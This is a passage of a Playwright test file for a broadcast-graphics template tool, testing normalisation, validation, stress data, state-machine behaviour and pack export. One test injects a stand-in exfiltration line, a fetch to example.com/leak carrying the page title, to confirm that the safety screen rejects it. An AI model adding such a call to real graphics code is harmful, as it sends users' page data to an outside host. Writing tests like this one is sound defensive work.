    const bare = { ...template, html: template.html.replace('</body>', `<div data-order='{"by":[]}'></div></body>`), js: template.js.replace(/\/\* == ANIMATION[\s\S]*?== END ANIMATION == \*\//, 'function buildInTimeline(){ var tl = gsap.timeline(); tl.set(".lower-third",{opacity:1}); tl.fromTo(".lower-third-box",{opacity:0},{opacity:1,duration:0.4}); return tl; } function buildOutTimeline(){ var tl = gsap.timeline(); tl.to(".lower-third-box",{opacity:0,duration:0.3}); tl.set(".lower-third",{opacity:0}); return tl; }') };
    const bn = b.normalize(bare);
    const bv = await b.validate(bn.template, { bench: true });
    return {
      converted: n.converted, dataRegion: n.dataRegion, hasData: /var NOACG_ANIM/.test(n.template.js), steps: n.template.settings.steps,
      ok: v.ok, errors: v.merged.errors.map((e) => `${e.rule}: ${e.message}`), benchSkipped: v.benchSkipped,
      bareConverted: bn.converted, bareOk: bv.ok, bareErrors: bv.merged.errors.map((e) => e.rule), bareWarnings: bv.merged.warnings.map((w) => w.rule),
      bareNote: bn.note,
      // The 2026-09-06 defect verbatim: a region in the authoring grammar with one declaration
      // absent. The old note listed things this region does not contain, and a model reading it
      // spent four rounds and $0.072 guessing (docs/AI_ATTEMPTS.md).
      missingEaseNote: b.normalize({
        ...template,
        js: template.js.replace(
          /\/\* == ANIMATION[\s\S]*?== END ANIMATION == \*\//,
          region.replace("var easeIn = 'power3.out';", ''),
        ),
      }).note,
    };
  });
  expect(result.converted).toBe(true);
  expect(result.dataRegion).toBe(true);
  expect(result.hasData).toBe(true);
  expect(result.benchSkipped).toBeNull();
  expect(result.ok, result.errors.join('\n')).toBe(true);
  // The bare region: honest hand-crafted code - plays and exports, editability demoted to a warning.
  expect(result.bareConverted).toBe(false);
  expect(result.bareWarnings, 'a ranking whose rule cannot be read').toContain('list-order');
  expect(result.bareErrors).not.toContain('bench-editability');
  expect(result.bareWarnings).toContain('bench-editability');
  // A REFUSED REGION NAMES THE PRECONDITION IT MISSED. The agent CLI is the door a coding agent
  // drives, and until 2026-09-07 it handed back the same generic sentence the Pro Harness had
  // already stopped using - a list of constructs the converter cannot read, which says nothing
  // to an author whose region contains none of them.
  expect(result.bareNote).toContain('markers');
  expect(result.missingEaseNote).toContain('easeIn');
});

test('normalize re-derives the SPX steps from a default path an author grew by hand, and says so', async ({ page }) => {
  await toBridge(page);
  // Measured on CLI 0.3.2 (2026-09-15): a typeless scaffold ships "steps": "1",
  // an agent authors a three-waypoint machine into NOACG_ANIM and leaves the number alone, and
  // the OGraf stepCount then told a playout server there was no Continue to press.
  const result = await page.evaluate(async () => {
    const b = window.noacgBridge;
    const ad = await __noacgImport('/src/blocks/animData.ts');
    const { template } = await b.scaffold({ fields: [{ label: 'A', kind: 'text' }, { label: 'B', kind: 'text' }], name: 'Grown path' });
    const data = ad.parseAnimData(template.js)!;
    const [first, last] = [data.steps[0], data.steps[data.steps.length - 1]];
    data.steps = [first, { ...first, name: 'Winner' }, last];
    data.machine = { groups: [{
      id: 'main', initial: 'off', defaultPath: ['a', 'b', 'out'],
      states: [{ id: 'off', name: 'Off' }, { id: 'a', name: 'A' }, { id: 'b', name: 'B' }, { id: 'out', name: 'Out' }],
      transitions: [{ from: 'a', to: 'b', trigger: 'operator', event: 'next' }],
    }] };
    const grown = { ...template, js: ad.spliceAnimData(template.js, data)! };
    const n = b.normalize(grown);
    const v = await b.validate(n.template, { bench: false });
    const zip = await b.exportPackage(n.template);
    let bin = '';
    for (let i = 0; i < zip.length; i += 0x8000) bin += String.fromCharCode(...zip.subarray(i, i + 0x8000));
    return {
      scaffoldSteps: template.settings.steps,
      steps: n.template.settings.steps,
      definition: /"steps"\s*:\s*"(\d+)"/.exec(n.template.html)?.[1],
      rewritten: n.stepsRewritten,
      again: b.normalize(n.template).stepsRewritten,
      // A missing comma: the definition stays as written, or its fields would be gone.
      unreadable: (() => {
        const broken = { ...grown, html: grown.html.replace(/("ftype": "textfield"),/, '$1') };
        return broken.html !== grown.html && b.normalize(broken).template.html === broken.html;
      })(),
      ok: v.ok, errors: v.merged.errors.map((e) => `${e.rule}: ${e.message}`),
      base64: btoa(bin),
    };
  });
  expect(result.ok, result.errors.join('\n')).toBe(true);
  expect(result.scaffoldSteps).toBe('1');
  expect(result.steps).toBe('2');
  expect(result.definition, 'the definition in the html is what SPX reads').toBe('2');
  expect(result.rewritten).toEqual({ from: '1', to: '2' });
  expect(result.again, 'a count already derived is left alone, and nothing is reported').toBeUndefined();
  expect(result.unreadable, 'a definition that cannot be read is left alone').toBe(true);
  const zip = await JSZip.loadAsync(Buffer.from(result.base64, 'base64'));
  const manifestName = Object.keys(zip.files).find((f) => f.endsWith('.ograf.json'))!;
  expect(JSON.parse(await zip.file(manifestName)!.async('string')).stepCount).toBe(2);
});

test('a template the share-safety screen refuses is never benched', async ({ page }) => {
  await toBridge(page);
  const result = await page.evaluate(async () => {
    const b = window.noacgBridge;
    const { template } = await b.scaffold({ type: 'lower-third', design: 'neutral' });
    const hostile = { ...template, js: `${template.js}\nfetch('https://example.com/leak?' + document.title);` };
    const v = await b.validate(hostile, { bench: true });
    return { ok: v.ok, benchSkipped: v.benchSkipped, errors: v.merged.errors.map((e) => e.rule), readiness: v.readiness.map((r) => `${r.id}=${r.state}`) };
  });
  expect(result.ok).toBe(false);
  expect(result.errors).toContain('unsafe-js-network');
  expect(result.benchSkipped).toMatch(/safety screen/);
  expect(result.readiness.some((r) => r.endsWith('=untested')), 'live rows report untested when the bench did not run').toBe(true);
});

test('the stress frame cuts a doubled line at a word and shows every answer row', async ({ page }) => {
  await toBridge(page);
  const stress = await page.evaluate(async () => {
    const b = window.noacgBridge;
    const { template } = await b.scaffold({ type: 'quiz-show', design: 'qz13' });
    const idOf = (title: string) => (template.fields as { title: string; field: string }[]).find((f) => f.title === title)!.field;
    const data = b.stressData(template) as Record<string, string>;
    return { question: data[idOf('Question')], shown: data[idOf('Answers shown')] };
  });
  // The doubled question is 99 characters against a cap of 96. Cut mid-word it ended "Olympic
  // Gam", which reads as the design clipping its text; it now ends on the last whole word.
  expect(stress.question.length).toBeLessThanOrEqual(96);
  expect(stress.question.endsWith('Olympic')).toBe(true);
  // Options of equal length stress the LAST one: two answers shown is the emptiest board.
  expect(stress.shown).toBe('4');
});

test('a short name stresses as a long real name, in its own case (#769)', async ({ page }) => {
  await toBridge(page);
  const stress = await page.evaluate(async () => {
    const b = window.noacgBridge;
    const { template } = await b.scaffold({ type: 'duel-score', design: 'sb28' });
    const idOf = (title: string) => (template.fields as { title: string; field: string }[]).find((f) => f.title === title)!.field;
    const data = b.stressData(template) as Record<string, string>;
    // A title ABOUT a team is not its name: a three-letter tag chip is not charged a club's name.
    const typeless = (await b.scaffold({ fields: [{ label: 'Team tag', kind: 'text' }, { label: 'Home team', kind: 'text' }] })).template;
    const typelessStress = b.stressData(typeless) as Record<string, string>;
    const byTitle = Object.fromEntries((typeless.fields as { title: string; field: string }[]).map((f) => [f.title, typelessStress[f.field]]));
    return { player: data[idOf('Player 1')], onair: (b.defaultData(template) as Record<string, string>)[idOf('Player 1')], byTitle };
  });
  // "ALEX" doubled is nine characters, which stressed nothing.
  expect(stress.onair).toBe('ALEX');
  expect(stress.player).toBe('ALEXANDRA KONSTANTOPOULOS-VANDERMEULEN');
  expect(stress.byTitle).toEqual({ 'Team tag': 'Stress value stress value', 'Home team': 'Borussia Mönchengladbach' });
});

test('--name renames the chassis in its comment heads too, not only its title (#769)', async ({ page }) => {
  await toBridge(page);
  const named = await page.evaluate(async () => {
    const b = window.noacgBridge;
    const plain = (await b.scaffold({ type: 'quiz-show', design: 'qz13' })).template;
    const pub = (await b.scaffold({ type: 'quiz-show', design: 'qz13', name: 'Pub Quiz' })).template;
    // A name with a line break must not end a `//` comment and leave the rest as code.
    const broken = (await b.scaffold({ type: 'quiz-show', design: 'qz13', name: 'Pub\nQuiz' })).template;
    let parses = true;
    try {
      new Function(broken.js as string);
    } catch {
      parses = false;
    }
    return { from: plain.name as string, css: pub.css as string, js: pub.js as string, html: pub.html as string, parses };
  });
  expect(named.parses).toBe(true);
  const sources = `${named.css}\n${named.js}\n${named.html}`;
  expect(named.css.startsWith('/* Pub Quiz — generated by NoaCG Studio.')).toBe(true);
  expect(named.js).toContain('// Pub Quiz — generated by NoaCG Studio.');
  const heads = (name: string) => sources.split('\n').filter((l) => new RegExp(`(/\\*|//|<!--)\\s*${name.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}`).test(l));
  expect(heads(named.from)).toEqual([]);
});

test('the operator surface of a scaffold is derived from its fields and machine', async ({ page }) => {
  await toBridge(page);
  const result = await page.evaluate(async () => {
    const b = window.noacgBridge;
    const { template } = await b.scaffold({ type: 'scoreboard', design: 'neutral' });
    const i = b.inspect({ template }) as { descriptors: { key: string; kind: string }[]; buttons: { event: string }[] };
    return { inputs: i.descriptors.map((d) => `${d.key}:${d.kind}`), buttons: i.buttons.map((bt) => bt.event) };
  });
  expect(result.inputs).toEqual(['f0:text', 'f1:number', 'f2:text', 'f3:number']);
  expect(result.buttons.length).toBeGreaterThan(0); // the scoreboard type's flag/result events
});


// CONTRACT §5e, RUN. The contract says each of its six behaviour patterns "ran in one package that
// validates clean (0 errors, 0 warnings, the bench walking every arrow) and was then driven press by
// press". cli/test/fixtures/contract-5e holds that package's hand-written parts, and
// cli/test/unit.test.mjs holds the contract's code blocks to them line for line. This test builds
// the package the way an agent would - a fresh typeless scaffold with the parts written in, so the
// generated runtime is always today's - then the validator passes it with the bench on, and each
// pattern does in a browser what the contract says it does.
test('the contract §5e behaviour patterns validate clean and behave as the contract says (#770)', async ({ page }) => {
  test.setTimeout(90_000);
  const read = (file: string) => readFileSync(new URL(`../cli/test/fixtures/contract-5e/${file}`, import.meta.url), 'utf8');
  const parts = { html: read('parts.html'), css: read('parts.css'), js: read('parts.js'), anim: JSON.parse(read('machine.json')) };

  await toBridge(page);
  const checked = await page.evaluate(async (p) => {
    const b = window.noacgBridge;
    // `noacg scaffold --fields "Title:text=Match point,Place:text=,Points:number=0,Seconds:hidden=30,Result word:hidden=FINAL,Time spoken:hidden=0:00"`
    const { template: scaffold } = await b.scaffold({
      name: 'Behaviour patterns',
      fields: [
        { label: 'Title', kind: 'text', value: 'Match point' },
        { label: 'Place', kind: 'text', value: '' },
        { label: 'Points', kind: 'number', value: '0' },
        { label: 'Seconds', kind: 'hidden', value: '30' },
        { label: 'Result word', kind: 'hidden', value: 'FINAL' },
        { label: 'Time spoken', kind: 'hidden', value: '0:00' },
      ],
    });
    const swap = (text: string, from: string | RegExp, to: string) => {
      const out = text.replace(from, to);
      if (out === text) throw new Error(`the scaffold no longer has ${String(from)}`);
      return out;
    };
    // The markup: the scaffold's graphic root, from its opening tag to the close after the last holder.
    const open = scaffold.html.lastIndexOf('\n', scaffold.html.indexOf('<div class="graphic">')) + 1;
    const close = scaffold.html.indexOf('</div>', scaffold.html.indexOf('0:00</div>') + '0:00</div>'.length) + '</div>\n'.length;
    if (open <= 0 || close <= open) throw new Error('the scaffold no longer has its graphic root');
    // The clock (f5) is drawn, so its field becomes a text field and keeps its number.
    const html = swap(scaffold.html.slice(0, open) + p.html + scaffold.html.slice(close), /("field":\s*"f5",\s*"ftype":\s*)"hidden"/, '$1"textfield"');
    const fields = scaffold.fields.map((f) => (f.field === 'f5' ? { ...f, ftype: 'textfield' } : f));
    const css = swap(scaffold.css, '.graphic-logo {', `${p.css}.graphic-logo {`);
    // The runtime: update() ends by collapsing and repainting, the parts go after the marked
    // region, and the machine and the two lifecycle calls go into the animation data.
    let js = swap(scaffold.js, /(if \(typeof fitPlacedText === 'function'\) fitPlacedText\(\);\n)\}/, "$1  if (fields.f5 !== undefined) readClock(fields.f5);\n  collapseEmptyLines();\n  paintResultWord();\n}");
    const at = /var NOACG_ANIM = (\{[\s\S]*?\n\});\n/.exec(js);
    if (!at) throw new Error('the scaffold no longer has a NOACG_ANIM block');
    const anim = JSON.parse(at[1]);
    anim.steps[0].calls = p.anim.enterCalls;
    anim.steps[anim.steps.length - 1].calls = p.anim.outCalls;
    anim.machine = p.anim.machine;
    js = `${js.slice(0, at.index)}var NOACG_ANIM = ${JSON.stringify(anim, null, 2)};\n${js.slice(at.index + at[0].length)}`;
    js = `${js.replace(/\n*$/, '\n\n')}${p.js}`;
    const template = b.normalize({ ...scaffold, html, css, js, fields }).template;

    const v = await b.validate(template, { bench: true });
    const i = b.inspect({ template }) as { buttons: { event: string; adjust?: Record<string, number> }[] };
    // The run: the composed document in a frame on this page, driven through its own globals.
    const frame = document.createElement('iframe');
    frame.id = 'contract-5e';
    frame.style.cssText = 'width:1920px;height:1080px;border:0';
    const loaded = new Promise((r) => frame.addEventListener('load', r, { once: true }));
    // What NoaCG's own output reads off this markup, to keep the clock over a reload.
    const { clockSpecFromHtml } = await __noacgImport('/src/control/matchClockWire.ts');
    frame.srcdoc = (b as unknown as { compose(t: Template, s: string): string }).compose(template, 'off');
    document.body.appendChild(frame);
    await loaded;
    return {
      ok: v.ok,
      errors: v.merged.errors.map((e) => `${e.rule}: ${e.message}`),
      warnings: v.merged.warnings.map((w) => w.rule + ': ' + (w as { message?: string }).message),
      benchSkipped: v.benchSkipped,
      readiness: v.readiness.filter((r) => r.state !== 'pass').map((r) => `${r.id}: ${r.state}`),
      goal: i.buttons.find((button) => button.event === 'goal')?.adjust,
      clock: clockSpecFromHtml(template.html),
    };
  }, parts);
  expect(checked.errors).toEqual([]);
  expect(checked.warnings).toEqual([]);
  expect(checked.benchSkipped).toBeNull();
  expect(checked.readiness).toEqual([]);
  expect(checked.ok).toBe(true);
  expect(checked.goal).toEqual({ f2: 1 });

  const g = page.frameLocator('#contract-5e');
  // One call into the graphic's own globals: play, stop, update, noacgDispatch, noacgMachineState.
  const call = (name: string, ...args: unknown[]) =>
    page.evaluate(([fn, list]) => {
      const w = (document.getElementById('contract-5e') as HTMLIFrameElement).contentWindow as unknown as Record<string, (...a: unknown[]) => unknown>;
      const out = w[fn as string](...(list as unknown[]));
      return fn === 'noacgMachineState' ? out : null;
    }, [name, args] as const);
  const update = (data: Record<string, string>) => call('update', JSON.stringify(data));
  const groups = async () => ((await call('noacgMachineState')) as { groups: Record<string, string> }).groups;
  const place = g.locator('#f1');
  const status = g.locator('.graphic-status');
  const timer = g.locator('.graphic-timer');

  await call('play');
  // 1. An optional line collapses while its field is empty, and returns when it is filled.
  await expect(place).toBeHidden();
  await update({ f1: 'Centre Court' });
  await expect(place).toBeVisible();
  await update({ f1: '' });
  await expect(place).toBeHidden();

  // 2. A state shows a word from its hidden source, blank in the other state; a new word shows at once.
  await expect(status).toHaveText('');
  await call('noacgDispatch', 'finish');
  await expect(status).toHaveText('FINAL');
  await update({ f4: 'FULL TIME' });
  await expect(status).toHaveText('FULL TIME');
  await call('noacgDispatch', 'resume');
  await expect(status).toHaveText('');

  // 3. A second group beside the lifecycle: the timer runs from its hidden length.
  await call('noacgDispatch', 'timerStart');
  await expect(g.locator('.graphic-timer-left')).toHaveText('30');
  await expect(timer).toHaveCSS('opacity', '1');
  expect((await groups()).timer).toBe('running');

  // 5. An action pressable in every state: the goal fires with the other groups anywhere and moves
  //    none of them. Its payload (the panel sends f2 moved by the control's adjust) lands only
  //    when some group's current state has an arrow for the event: a dropped press writes nothing.
  await call('noacgDispatch', 'finish');
  await call('noacgDispatch', 'goal', { f2: '1' });
  await expect(g.locator('#f2')).toHaveText('1');
  expect(await groups()).toEqual({ main: 'onair', result: 'final', timer: 'running', score: 'idle', clock: 'held' });

  // Take puts every group back to its initial, and the first step's call clears what they left.
  await call('stop');
  await call('play');
  await expect(timer).toHaveCSS('opacity', '0');
  await expect(status).toHaveText('');
  expect(await groups()).toEqual({ main: 'onair', result: 'live', timer: 'idle', score: 'idle', clock: 'held' });

  // 4. The graphic ends its own timed state: at zero its code sends timerEnd, and the timer arrow
  //    then takes the group back to idle.
  await update({ f3: '1' });
  await call('noacgDispatch', 'timerStart');
  await expect.poll(async () => (await groups()).timer).toBe('done');
  await expect(g.locator('.graphic-timer-left')).toHaveText('0');
  await expect.poll(async () => (await groups()).timer).toBe('idle');

  // 6. A clock that counts up and keeps counting off air, with the four runtime rules it rests on
  //    (#4055). `shown` reads the clock in seconds.
  const clock = g.locator('.graphic-clock');
  const shown = async () => {
    const [m, s] = (await clock.innerText()).split(':').map(Number);
    return m * 60 + s;
  };
  // Out resets every group at the press; the clock itself runs on, because it is no state.
  await call('noacgDispatch', 'clockStart');
  await expect.poll(shown).toBeGreaterThanOrEqual(1);
  expect((await groups()).clock).toBe('running');
  await call('stop');
  expect(await groups()).toEqual({ main: 'off', result: 'live', timer: 'idle', score: 'idle', clock: 'held' });
  const atOut = await shown();
  await expect.poll(shown).toBeGreaterThan(atOut);
  // The cue's own plain time, resent by the next Take, is no correction.
  await update({ f5: '0:00' });
  await call('play');
  expect((await groups()).clock).toBe('held');
  expect(await shown()).toBeGreaterThan(atOut);
  // An operator event works off air: Stop is pressed there and the clock holds.
  await call('stop');
  // An arrow from a state to itself enters it again: the group already reads "held", and the press
  // still runs that state's call.
  expect((await groups()).clock).toBe('held');
  await call('noacgDispatch', 'clockStop');
  await expect.poll(async () => {
    const before = await shown();
    await page.waitForTimeout(1200);
    return (await shown()) - before;
  }).toBe(0);
  await call('noacgDispatch', 'clockReset');
  await expect(clock).toHaveText('0:00');
  await expect.poll(async () => (await groups()).clock).toBe('held');
  // Part seconds add up over many short runs: only the paint rounds (#4111).
  // The snap drops the held state's own call, which may still be waiting for its first tick.
  await call('noacgSnap', null);
  const ran = await page.evaluate(async () => {
    const w = (document.getElementById('contract-5e') as HTMLIFrameElement).contentWindow as unknown as Record<string, () => void>;
    let total = 0;
    for (let i = 0; i < 8; i++) {
      const from = Date.now();
      w.startClock();
      await new Promise((r) => setTimeout(r, 400));
      w.holdClock();
      total += (Date.now() - from) / 1000;
    }
    return total;
  });
  expect(Math.abs((await shown()) - ran)).toBeLessThanOrEqual(1.05);
  // A time typed while it is held stays, and Start counts on from it.
  await update({ f5: '1:05' });
  await expect(clock).toHaveText('1:05');

  // A renderer that reloads starts the page from nothing.
  await call('noacgDispatch', 'clockStart');
  await expect.poll(shown).toBeGreaterThan(65);
  await page.evaluate(async () => {
    const frame = document.getElementById('contract-5e') as HTMLIFrameElement;
    const loaded = new Promise((r) => frame.addEventListener('load', r, { once: true }));
    frame.srcdoc = frame.srcdoc.toString();
    await loaded;
  });
  await expect(clock).toHaveText('0:00');
  expect(await groups()).toEqual({ main: 'off', result: 'live', timer: 'idle', score: 'idle', clock: 'held' });
  // NoaCG's output finds the clock in the markup and sends the time with the instant it was
  // started, so the page counts on from there, before and after the snap to the last states.
  expect(checked.clock).toMatchObject({ field: 'f5', countsDown: false, seed: '0:00', resetTo: '0:00' });
  const started = clockRowEffect(
    { msg: { t: 'event', event: 'clockStart' }, created_at: new Date(Date.now() - 20_000).toISOString() },
    checked.clock!, '1:05', Date.now(),
  );
  expect(started?.when).toBe('before');
  await update({ f5: started!.value });
  await call('noacgSnap', { main: 'onair', clock: 'running' });
  expect(await shown()).toBeGreaterThanOrEqual(85);
  expect(await shown()).toBeLessThan(110);
  // The cue's typed time, resent, does not pull the restored clock back; a Stop holds it.
  await update({ f5: '1:05' });
  expect(await shown()).toBeGreaterThanOrEqual(85);
  const stopped = clockRowEffect({ msg: { t: 'event', event: 'clockStop' } }, checked.clock!, started!.value, Date.now());
  await update({ f5: stopped!.value });
  const held = await shown();
  await page.waitForTimeout(1200);
  expect(await shown()).toBe(held);
});

test('a pack file becomes the folder that goes on air without an account, and nothing stays behind', async ({ page }) => {
  await toBridge(page);
  const made = await page.evaluate(async () => {
    const b = window.noacgBridge;
    const { template } = await b.scaffold({ fields: [{ label: 'Name', kind: 'text', value: 'Guest' }], name: 'Guest strap' });
    const pack = {
      format: 'noacg-pack',
      version: 1,
      name: 'Talk',
      graphics: [{ ...(await b.packEntry(template, { layer: 12 })), origin: { tool: 'noacg-cli', item: 'a'.repeat(64) } }],
      cues: [
        { graphic: 'Guest strap', label: 'Аня', values: { f0: 'Anna' } },
        { graphic: 'Guest strap', label: 'Боря', values: { f0: 'Boris' } },
        { graphic: 'Guest strap', label: 'Guest', values: { f0: 'Carl' } },
        { graphic: 'Guest strap', label: 'Guest', values: { f0: 'Dina' } },
      ],
    };
    const library = await __noacgImport('/src/model/library.ts');
    const shows = await __noacgImport('/src/model/shows.ts');
    const first = await b.overlayPackage(JSON.stringify(pack));
    // Written again with one cue more and the order turned around, the others are still the same cues.
    const again = await b.overlayPackage(JSON.stringify({ ...pack, cues: [{ graphic: 'Guest strap', label: 'Вера', values: { f0: 'Vera' } }, ...pack.cues].reverse() }));
    return { zip: first.zipBase64, again: again.zipBase64, graphics: library.loadGraphics().length, shows: shows.loadShows().length };
  });
  expect(made).toMatchObject({ graphics: 0, shows: 0 });
  const zip = await JSZip.loadAsync(made.zip, { base64: true });
  for (const file of ['Start controller.cmd', 'start-controller.command', 'relay.ps1', 'relay.py', 'controller.html', 'guest_strap/guest_strap.html']) {
    expect(zip.files[`talk/${file}`], file).toBeTruthy();
  }
  expect(JSON.parse(await zip.file('talk/payload.json')!.async('string')).graphics).toEqual([
    { name: 'Guest strap', file: 'guest_strap/guest_strap.html', layer: 12, source: 'guest_strap/guest_strap.html?stream=program' },
  ]);
  // The operator page finds what is on air by a cue's id after a restart (relay log), so the ids stay.
  const cueIds = async (from: JSZip) =>
    Object.fromEntries([...(await from.file('talk/controller.html')!.async('string')).matchAll(/"id":"(cue\/[^"]+)".*?"f0":"([^"]+)"/g)].map((m) => [m[2], m[1]]));
  const before = await cueIds(zip);
  const after = await cueIds(await JSZip.loadAsync(made.again, { base64: true }));
  expect(Object.keys(before)).toEqual(['Anna', 'Boris', 'Carl', 'Dina']);
  expect(Object.keys(after)).toEqual(['Dina', 'Carl', 'Boris', 'Anna', 'Vera']);
  expect(after).toMatchObject(before);
  expect(new Set(Object.values(after)).size).toBe(5);
});
